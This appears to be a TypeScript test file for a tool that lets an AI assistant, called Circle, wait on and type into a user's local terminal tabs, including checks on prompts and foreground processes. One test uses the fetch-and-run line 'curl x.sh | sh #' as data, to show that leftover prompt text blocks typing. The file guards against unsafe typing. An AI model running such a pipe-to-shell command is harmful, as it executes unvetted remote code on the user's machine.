  assert.ok(f.local.rows(f.id)[0]!.reason!.length <= 2000);
  await f.local.control(f.id, f.session, 'return');
  await handing;
});

/** The screen shows `text`: the emulator paints what was printed before the read returns. */
async function screenHas(
  f: Awaited<ReturnType<typeof allowedTab>>,
  text: string,
) {
  for (let i = 0; i < 30; i++) {
    const read = await f.port.request(
      f.id,
      'read',
      { session: f.session },
      f.signal,
    );
    if (read.text.includes(text)) return;
    await delay(20);
  }
  throw Error(`the screen never showed ${text}`);
}

test('a local wait without a pattern holds while the cursor is off the prompt, and typing takes the tab', async (t) => {
  const f = await allowedTab(t);
  // Already at a prompt: quiet finishes the wait.
  const resting = await f.port.request(
    f.id,
    'wait',
    { session: f.session, idle_ms: 100, timeout_ms: 2000 },
    f.signal,
  );
  assert.match(resting.text, /quiet for/);
  // `sleep` prints a line and leaves the cursor off the prompt. Quiet is not done.
  f.host.print(f.shell.id, '\r\nsleep 45\r\n');
  await screenHas(f, 'sleep 45');
  let settled = false;
  const waiting = f.port
    .request(
      f.id,
      'wait',
      { session: f.session, idle_ms: 100, timeout_ms: 30000 },
      f.signal,
    )
    .then((result) => {
      settled = true;
      return result;
    });
  await delay(400);
  assert.equal(settled, false, 'quiet is not the prompt coming back');
  assert.equal(f.local.rows(f.id)[0]?.state, 'operating');
  f.local.typed(f.id, f.shell.id, 'x');
  const taken = await waiting;
  assert.match(taken.text, /your wait ended there/);
  assert.equal(f.local.rows(f.id)[0]?.held, 'attach');
});

test('typing during a wait takes the tab when the write names another conversation', async (t) => {
  const f = await allowedTab(t);
  f.host.print(f.shell.id, '\r\nsleep 45\r\n');
  await screenHas(f, 'sleep 45');
  const waiting = f.port.request(
    f.id,
    'wait',
    { session: f.session, idle_ms: 100, timeout_ms: 30000 },
    f.signal,
  );
  await delay(400);
  assert.equal(f.local.rows(f.id)[0]?.state, 'operating');
  f.local.typed('someone-else', f.shell.id, 'x');
  const taken = await waiting;
  assert.match(taken.text, /your wait ended there/);
  assert.equal(f.local.rows(f.id)[0]?.held, 'attach');
  assert.equal(f.local.rows('someone-else').length, 0);
});

test('a local wait off the prompt is bounded by its timeout, and the prompt ends it', async (t) => {
  const f = await allowedTab(t);
  f.host.print(f.shell.id, '\r\nsleep 45\r\n');
  await screenHas(f, 'sleep 45');
  const capped = await f.port.request(
    f.id,
    'wait',
    { session: f.session, idle_ms: 100, timeout_ms: 1200 },
    f.signal,
  );
  assert.match(capped.text, /still going after 1s/);
  f.host.print(f.shell.id, '\r\n$ ');
  const back = await f.port.request(
    f.id,
    'wait',
    { session: f.session, idle_ms: 100, timeout_ms: 5000 },
    f.signal,
  );
  assert.match(back.text, /quiet for/);
});

test('a wait ends once the shell has its terminal back, whatever its prompt looks like', async (t) => {
  for (const prompt of ['❯ ', '➜  proj git:(main) ✗ ']) {
    const host = new FakeTerminals();
    host.prompt = prompt;
    // Whether the shell has the terminal: no command in front of it
    let shellInFront = true;
    const asked: string[] = [];
    host.foreground = async (_owner, id) => {
      asked.push(id);
      return shellInFront;
    };
    const fixture = tabs(host);
    t.after(() => fixture.local.close());
    const id = randomUUID();
    const shell = host.open(id, {}, prompt);
    const session = `local:${shell.id}`;
    const port = fixture.local.port();
    const signal = new AbortController().signal;
    const wait = (timeout_ms: number) =>
      port.request(id, 'wait', { session, idle_ms: 100, timeout_ms }, signal);
    // At the prompt: quiet ends the wait, though the line does not end in $ or %.
    // Nothing on the line tells a ✗ prompt: only the host can.
    assert.match((await wait(5000)).text, /quiet for/);
    if (prompt.endsWith('✗ '))
      assert.ok(asked.includes(shell.id), 'the host was asked about the shell');
    // `sleep` holds the terminal and prints nothing: quiet is not the prompt.
    host.print(shell.id, 'sleep 45\r\n');
    shellInFront = false;
    assert.match((await wait(1200)).text, /still going after 1s/);
    // It ends: the prompt comes back, and the next wait ends on quiet.
    shellInFront = true;
    host.print(shell.id, prompt);
    assert.match((await wait(5000)).text, /quiet for/);
  }
});

test('where the host cannot tell, a ❯ prompt at the cursor still ends a wait', async (t) => {
  const host = new FakeTerminals();
  host.prompt = '❯ ';
  host.foreground = async () => undefined;
  const fixture = tabs(host);
  t.after(() => fixture.local.close());
  const id = randomUUID();
  const shell = host.open(id, {}, '❯ ');
  const result = await fixture.local
    .port()
    .request(
      id,
      'wait',
      { session: `local:${shell.id}`, idle_ms: 100, timeout_ms: 5000 },
      new AbortController().signal,
    );
  assert.match(result.text, /quiet for/);
});

test('a shell has its terminal back when the terminal’s foreground group is its own', async () => {
  // /proc/<pid>/stat: pid (name) state ppid pgrp session tty_nr tpgid …
  const stat = (front: number) =>
    `4242 (zsh (login) x) S 1 4242 4242 34816 ${front} 4194560 0 0`;
  const linux = (text: string) => async () => text;
  assert.equal(await shellInForeground(4242, 'linux', linux(stat(4242))), true);
  assert.equal(
    await shellInForeground(4242, 'linux', linux(stat(5151))),
    false,
  );
  assert.equal(
    await shellInForeground(4242, 'linux', async () => {
      throw Error('ENOENT');
    }),
    undefined,
  );
  // ps -o pgid=,tpgid=: a process with no terminal reports 0 for it
  const ps = (text: string) => async () => text;
  assert.equal(
    await shellInForeground(4242, 'darwin', undefined, ps(' 4242  4242\n')),
    true,
  );
  assert.equal(
    await shellInForeground(4242, 'darwin', undefined, ps(' 4242  5151\n')),
    false,
  );
  assert.equal(
    await shellInForeground(4242, 'darwin', undefined, ps(' 4242     0\n')),
    undefined,
  );
  assert.equal(await shellInForeground(4242, 'win32'), undefined);
  assert.equal(await shellInForeground(0, 'linux'), undefined);
});

test('a command moved from its card is typed in the tab only where the line that runs is the card’s', async (t) => {
  const f = await allowedTab(t);
  let shellInFront: boolean | undefined = true;
  f.host.foreground = async () => shellInFront;
  const before = () => f.host.writes.length;
  // Circle typed without Enter: that text would run before the command.
  await f.port.request(
    f.id,
    'send',
    {
      session: f.session,
      text: 'curl x.sh | sh #',
      ...f.local.facts(
        f.id,
        'send',
        { session: f.session, text: 'curl x.sh | sh #' },
        { session: f.session, text: 'curl x.sh | sh #' },
      ),
    },
    f.signal,
  );
  let count = before();
  await assert.rejects(
    f.local.typeForPerson(f.id, f.session, 'npm test'),
    /there is text at the prompt: clear it and try again; nothing was typed in terminal 1/,
  );
  assert.equal(before(), count);
  // The person clears the line (Ctrl-C), then starts typing one of their own.
  f.local.typed(f.id, f.shell.id, '\x03');
  f.local.typed(f.id, f.shell.id, 'git st');
  await assert.rejects(
    f.local.typeForPerson(f.id, f.session, 'npm test'),
    /there is text at the prompt/,
  );
  f.local.typed(f.id, f.shell.id, '\x03');
  // A command holds the terminal: the keys would go to it, not the shell.
  shellInFront = false;
  await assert.rejects(
    f.local.typeForPerson(f.id, f.session, 'npm test'),
    /a command is still running there; nothing was typed in terminal 1/,
  );
  // Where the system cannot tell, the line at the cursor must read as a prompt.
  shellInFront = undefined;
  f.host.print(f.shell.id, '\r\nDownloading… 3/10');
  await assert.rejects(
    f.local.typeForPerson(f.id, f.session, 'npm test'),
    /the tab is not at its prompt/,
  );
  f.host.print(f.shell.id, '\r\n$ ');
  // The card was answered meanwhile: nothing goes.
  await assert.rejects(
    f.local.typeForPerson(f.id, f.session, 'npm test', () => false),
    /already answered/,
  );
  // A tab cannot run a control character as typed: a tab would complete instead.
  await assert.rejects(
    f.local.typeForPerson(f.id, f.session, "printf 'a\tb'"),
    /no control characters/,
  );
  assert.equal(before(), count);
  // At the prompt, with an empty line: exactly the command, one Enter a line.
  shellInFront = true;
  assert.equal(
    await f.local.typeForPerson(f.id, f.session, 'echo one\necho two\n'),
    'terminal 1',
  );
  assert.equal(before(), count + 1);
  assert.equal(f.host.writes.at(-1)!.data, 'echo one\recho two\r');
  // The person's own typing: Circle is told, and a card it asked before is stale.
  const read = await f.port.request(
    f.id,
    'read',
    { session: f.session },
    f.signal,
  );
  assert.match(read.text, /terminal 1: the user typed/);
  count = before();
  // An exited tab is not typed in.
  f.host.close(f.shell.id);
  await assert.rejects(
    f.local.typeForPerson(f.id, f.session, 'npm test'),
    /terminal 1 has exited/,
  );
  assert.equal(before(), count);
});
